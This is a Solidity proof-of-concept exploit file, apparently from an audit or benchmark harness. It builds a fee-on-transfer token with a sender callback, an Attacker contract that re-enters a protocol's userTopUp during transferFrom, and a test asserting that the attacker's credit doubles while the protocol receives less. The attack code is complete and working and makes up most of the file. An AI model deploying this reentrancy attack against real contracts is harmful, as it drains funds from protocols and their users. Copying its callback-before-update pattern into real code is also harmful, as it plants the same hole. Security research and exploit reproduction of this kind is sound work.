// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IBlueprintTopUp_9020_L01_r1 {
    function userTopUp(address tokenAddress, uint256 amount) external;
}

interface ITokensToSend_9020_L01_r1 {
    function tokensToSend() external;
}

contract FeeToken_9020_L01_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
        emit Transfer(address(0), to, amount);
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "bal");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        emit Transfer(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "bal");
        require(allowance[from][msg.sender] >= amount, "allow");

        if (from.code.length > 0) {
            ITokensToSend_9020_L01_r1(from).tokensToSend();
        }

        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;

        uint256 fee = amount / 10;
        uint256 net = amount - fee;
        balanceOf[to] += net;
        balanceOf[address(0xdead)] += fee;

        emit Transfer(from, to, net);
        emit Transfer(from, address(0xdead), fee);
        return true;
    }
}

contract Attacker_9020_L01_r1 {
    IBlueprintTopUp_9020_L01_r1 public blueprint;
    FeeToken_9020_L01_r1 public token;
    uint256 public amount;
    bool public active;
    bool public reentered;

    function attack(address _blueprint, address _token, uint256 _amount) external {
        blueprint = IBlueprintTopUp_9020_L01_r1(_blueprint);
        token = FeeToken_9020_L01_r1(_token);
        amount = _amount;
        active = true;
        reentered = false;

        token.approve(_blueprint, type(uint256).max);
        blueprint.userTopUp(_token, _amount);
        active = false;
    }

    function tokensToSend() external {
        require(msg.sender == address(token), "only token");
        if (active && !reentered) {
            reentered = true;
            blueprint.userTopUp(address(token), amount);
        }
    }
}

contract Exploit_9020_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        FeeToken_9020_L01_r1 token = new FeeToken_9020_L01_r1();
        Attacker_9020_L01_r1 attacker = new Attacker_9020_L01_r1();

        _attacker(address(attacker));
        _protocol(address(blueprint));
        _measureToken(address(token));

        blueprint.addPaymentAddress(address(token));

        uint256 amount = 100e18;
        token.mint(address(attacker), amount * 2 + 1e18);
        attacker.attack(address(blueprint), address(token), amount);

        uint256 credit = blueprint.userTopUpMp(address(attacker), address(token));
        uint256 received = token.balanceOf(blueprint.feeCollectionWalletAddress());

        assertEq(credit, amount * 2, "reentrancy did not double credit");
        assertLt(received, credit, "credit not inflated vs received");
    }
}
